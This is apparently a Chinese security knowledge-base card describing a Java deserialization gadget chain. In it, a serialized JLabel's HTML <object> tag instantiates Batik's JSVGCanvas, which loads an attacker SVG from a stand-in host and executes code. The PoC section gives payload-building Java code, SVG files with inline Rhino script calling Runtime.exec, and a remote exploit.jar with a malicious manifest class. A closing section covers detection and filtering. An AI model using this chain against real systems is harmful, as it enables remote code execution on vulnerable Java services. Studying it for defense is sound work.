---
id: web-java-deser-jlabel-object-tag-batik-svg-rce
title: JLabel 反序列化触发 Swing HTML object 组件实例化：Batik JSVGCanvas 远程 SVG 脚本/远程 Jar RCE
type: scenario
domain: web
path: web/java/deserialization/jdk
technique: jlabel-deser-swing-html-object-batik-svg-rce
tags:
- java
- deserialization
- gadget
- javax-swing
- jlabel
- objectview
- batik
- jsvgcanvas
- svg
- rhino
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1093
  verified_at: '2026-12-12T21:54:23+08:00'
  notes: 已对照原文全文与10张图片核对：ObjectView反射实例化JSVGCanvas并调用setURI、Rhino内联与MANIFEST jar两条脚本落点均与截图一致；JDK 8u381本机独立探针复现serialize与deserialize两侧均触发单String setter、无-Dswing.html.object=true时不触发，JLabel构造器updateUI与JComponent ReadObjectCallback机制经8u381源码确认；已补充Class.forName初始化标志随JDK版本差异说明；Batik完整命令执行未本机复跑
url: /docs/web/java/deserialization/jdk/web-java-deser-jlabel-object-tag-batik-svg-rce/
draft: false
kb_aliases:
- JLabel 反序列化 RCE
- Swing HTML object 反序列化触发
- ObjectView 反序列化
- JSVGCanvas 远程 SVG 执行
- SVG text/ecmascript Rhino RCE
- batik-swing gadget
- html.disable 序列化 payload
---

## 一句话结论

当目标有 Java 原生反序列化入口、classpath 含 Batik 且 JDK 允许 Swing HTML `<object>` 组件实例化时，可提交一个序列化的 `javax.swing.JLabel`：其 `text` 是带 `<object classid='org.apache.batik.swing.JSVGCanvas'><param name='URI' value='http://attacker/x.svg'>` 的 HTML，并设置 client property `html.disable=false`。目标 `readObject` 时 `JComponent` 注册的 `ObjectInputValidation` 会在对象图读完后调用 `SwingUtilities.updateComponentTreeUI` → `BasicLabelUI.installUI` → `BasicHTML.updateRenderer` → `ObjectView.createComponent`，反射实例化 JSVGCanvas 并调用 `setURI` 远程加载攻击者 SVG；SVG 内的 `text/ecmascript` 脚本由 Batik 的 Rhino 直接执行 Java 代码，或 `application/java-archive` 脚本下载远程 jar 并执行 MANIFEST 指定的 `EventListenerInitializer`/`ScriptHandler`，两条路均可 RCE。

## 原理

- **JLabel 原生可序列化且带反序列化后回调**：`javax.swing.JLabel` 继承 `JComponent`（`Serializable`）。`JComponent.readObject` 通过 `ObjectInputStream.registerValidation` 注册 `ReadObjectCallback`，在**整个对象图读取完成之后**（validation 阶段）对每个组件根调用 `SwingUtilities.updateComponentTreeUI`。
- **回调触发 HTML 渲染**：`updateComponentTreeUI → updateUI()` 安装 look&feel UI；`BasicLabelUI.installUI → installComponents → BasicHTML.updateRenderer(c, c.getText())`，当 text 以 `<html>` 开头且 `html.disable` 不为 `Boolean.TRUE` 时解析 HTML 并构建视图树。
- **ObjectView 的反射原语**：HTML 视图工厂把 `<object>` 标签映射到 `ObjectView`；`ObjectView.createComponent()` 取 `classid` 属性，`Class.forName(classname, <初始化标志>, 线程上下文类加载器)` 后 `newInstance()`（初始化标志随 JDK 版本不同：原文旧 JDK 反编译为 `true`，8u381 源码为 `false` 且先做 `Component.isAssignableFrom` 预检；均要求 public 无参构造、`instanceof java.awt.Component`），再 `setParameters` 用 `Introspector` 找单 String 参数的可写属性，对每个 `<param name="属性">` 调用对应 setter。
- **接到 Batik**：`org.apache.batik.swing.JSVGCanvas` 是无参构造的 `Component` 子类，`param name="URI"` 会调用 `setURI(String)` → `loadSVGDocument(uri)`，Batik 随后异步下载并解析攻击者 SVG。
- **脚本落点 A（内联 Rhino，不需要远程 jar）**：SVG 中 `<script type="text/ecmascript">` 由 Batik 的 Rhino 解释器执行，可 `importPackage(Packages.java.lang)` 后直接调用 `Runtime.getRuntime().exec(...)`；执行时机是 SVGLoad 事件派发时 `BaseScriptingEnvironment` 的 `RhinoInterpreter.evaluate`。需要 classpath 存在 batik-script/Rhino。
- **脚本落点 B（远程 jar）**：SVG 中 `<script type="application/java-archive" xlink:href="http://attacker/exploit.jar"/>` 会让 `BaseScriptingEnvironment.loadScript` 用 `DocumentJarClassLoader`（URLClassLoader）下载并加载 jar，读取其 `META-INF/MANIFEST.MF`：`Script-Handler` 类被实例化并调用 `ScriptHandler.run(document, window)`；`SVG-Handler-Class` 类被实例化并调用 `EventListenerInitializer.initializeEventListeners(document)`。命令写在实现方法内即可，不依赖 Rhino。
- **序列化侧同样触发**：`JLabel.writeObject` 在组件已有 UI 时会调用 `ui.installUI(this)`，同样进入 updateRenderer → ObjectView，因此该对象在 `writeObject` 与 `readObject` 两侧都会落地（常见调用栈正是序列化侧）；对攻击者而言，受害侧 readObject 的 validation 回调是主利用面。
- **JDK 侧的 `<object>` 开关**：`HTMLEditorKit.HTMLFactory` 依据 `SwingAccessor.getAllowHTMLObject()` 决定返回真正实例化的 `ObjectView(elem)` 还是只显示 `??` 占位的 `ObjectView(elem, false)`；BasicHTML 渲染路径会用系统属性 `swing.html.object`（缺省 false）覆盖该开关。因此较新的 JDK 8 更新版本默认不实例化，需要目标 JVM 显式 `-Dswing.html.object=true`，或运行在尚未引入该限制的旧 JDK 上。

## 触发条件

- 目标存在 Java 原生反序列化入口，攻击者能控制 `readObject` 的字节流（若应用把不可信数据序列化，`writeObject` 侧同样可触发）。
- JDK 允许 BasicHTML 的 `<object>` 组件实例化：旧 JDK 默认允许；较新 JDK 8 需 `-Dswing.html.object=true`。
- classpath 含 Batik：`batik-swing`（JSVGCanvas）为必需；脚本落点 A 还需 Rhino/batik-script，落点 B 还需 `DocumentJarClassLoader` 所在的 batik-script 等模块。
- 目标能出网访问攻击者 HTTP 服务（SVG 与 jar）；`javax.swing.*`、`org.apache.batik.*` 未被反序列化黑名单/`ObjectInputFilter` 拦截。
- 作为 classid 的类满足「`Component` 子类 + public 无参构造 + 单 String 参数 setter」，Batik `JSVGCanvas.setURI` 即典型。

## 利用步骤

1. 构造 payload 对象：`new JLabel()`，`putClientProperty("html.disable", false)`，把私有 `text` 字段反射写为 HTML（或直接 `setText`）：`<html><object classid="org.apache.batik.swing.JSVGCanvas"><param name="URI" value="http://attacker:8886/2.xml"></object></html>`。
2. `serialize(label)` 得到字节流，投递到目标的反序列化入口（请求字段、会话、消息队列等）。
3. 准备 SVG：JS 路线用 `text/ecmascript` 内联脚本 + `onload` 事件；jar 路线用 `application/java-archive` 指向同可控服务上的 jar。
4. jar 路线：恶意类实现 `org.w3c.dom.svg.EventListenerInitializer`（在 `initializeEventListeners` 中执行命令），jar 的 MANIFEST 写 `SVG-Handler-Class: Exploit`；也可实现 `org.apache.batik.script.ScriptHandler` 并写 `Script-Handler: Exploit`。
5. 目标 `readObject` 完成后 validation 回调触发 `updateComponentTreeUI → ObjectView → JSVGCanvas.setURI`，目标下载 SVG（及 jar）并执行脚本。
6. 未触发时排查：JDK 的 `swing.html.object` 开关、`html.disable` 是否被置 TRUE、Batik/Rhino 是否在 classpath、目标能否出网。

## PoC

payload 生成（本地生成，投递到目标 readObject）：

```java
import javax.swing.*;
import java.lang.reflect.Field;

JLabel label = new JLabel();
label.putClientProperty("html.disable", false);          // 不禁止 HTML 渲染
Field f = JLabel.class.getDeclaredField("text");
f.setAccessible(true);
f.set(label, "<html><object classid=\"org.apache.batik.swing.JSVGCanvas\">"
        + "<param name=\"URI\" value=\"http://attacker:8886/2.xml\"></object></html>");
byte[] payload = serialize(label);                        // 交给目标反序列化
```

SVG（JS 路线，Rhino 内联执行）：

```xml
<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">
  <circle cx="50" cy="50" r="50" fill="green" onload="showFrame()"/>
  <script type="text/ecmascript">
    importPackage(Packages.java.lang);
    function showFrame() { Runtime.getRuntime().exec("calc.exe"); }
  </script>
</svg>
```

SVG（jar 路线）+ MANIFEST + 恶意类：

```xml
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" version="1.0">
  <script type="application/java-archive" xlink:href="http://attacker:8887/exploit.jar"/>
  <text>Static text ...</text>
</svg>
```

```text
Manifest-Version: 1.0
SVG-Handler-Class: Exploit
```

```java
import org.w3c.dom.svg.EventListenerInitializer;
import org.w3c.dom.svg.SVGDocument;

public class Exploit implements EventListenerInitializer {
    public void initializeEventListeners(SVGDocument document) {
        try { Runtime.getRuntime().exec("calc.exe"); } catch (Exception e) { }
    }
}
```

机制自测说明：在 JDK 8u381 上用自写探针类（`JPanel` + 单 String setter）与 `classid=javax.swing.JLabel`+`param text` 验证——无论 `serialize` 还是 `deserialize` 侧，ObjectView 都会实例化 classid 类并调用 setter（需 `-Dswing.html.object=true`）；不加该属性时回退为 `??` 占位。Batik 侧的完整命令执行按原文环境复现，本机 classpath 无 Batik，未复跑。

## 变体与关联

- **同原语其它入口**：[[web-java-component-swing-html-object-classid-objectview-gadget]] 是同一 ObjectView 反射原语在「Swing 界面渲染不可信文本」场景的总卡（含 Component 子类枚举方法与 jar 路线）；[[web-java-component-pgjdbc-socketfactory-jlabel-batik-jsvgcanvas-rce]] 经 PgJDBC `socketFactory` 的「任意 String 构造」实例化 JLabel 触发；本卡增量是**反序列化入口**：序列化 JLabel + `JComponent.readObject` 的 validation 回调触发。
- **同 sink 其它入口**：[[web-java-deserialization-jndi-batik-jsvgcanvas-beanfactory-svg-jar]] 经 JNDI + Tomcat BeanFactory 调 `setURI`，走 jar 路线；本卡的 JSVGCanvas 由反序列化后的 HTML 渲染创建。
- **两条脚本落点可互换**：内联 Rhino 路线要求 batik-script/Rhino 且受目标版本对脚本的支持影响；jar 路线不依赖 Rhino，但要求目标能下载 jar 且版本允许 `application/java-archive` 脚本。
- **同源限制**：不同 Batik 版本对 script URL 与 SVG 文档 URL 的兼容性/同源检查不同；稳妥做法是把 SVG 与 jar 放在同一攻击者服务上。
- **同类其它 classid**：`org.apache.xalan.client.XSLTProcessorApplet`、有危险单 String setter 的图形组件等，判定标准仍是「Component + 无参构造 + 单 String setter」。
- **关联（客户端渲染侧）**：[[pentest-c2-cobaltstrike-cve-2022-39197-client-rce-counter]]。

## 检测与防御

- **检测**：反序列化流中出现 `javax.swing.JLabel`、`html.disable`、`<object classid=`、`org.apache.batik.swing.JSVGCanvas`；进程从外部 HTTP 拉取 SVG/jar、`DocumentJarClassLoader` 加载未知 jar、Rhino 执行外部脚本；JVM 启动参数含 `swing.html.object=true` 属高危配置。
- **防御**：不要对不可信数据使用原生反序列化；用 `ObjectInputFilter` 白名单并拒绝 `javax.swing.*`、`org.apache.batik.*`；保持 `swing.html.object` 默认关闭；移除或升级 Batik 并禁止 `application/java-archive` 脚本；限制应用出网与远程类加载。
- **加固**：黑名单需同时覆盖 JDK 的 `javax.swing.JLabel`/`JComponent`/`ObjectView` 与第三方 `org.apache.batik.*`，只封 `TemplatesImpl`/`JdbcRowSetImpl` 等常见类无法防御本链。
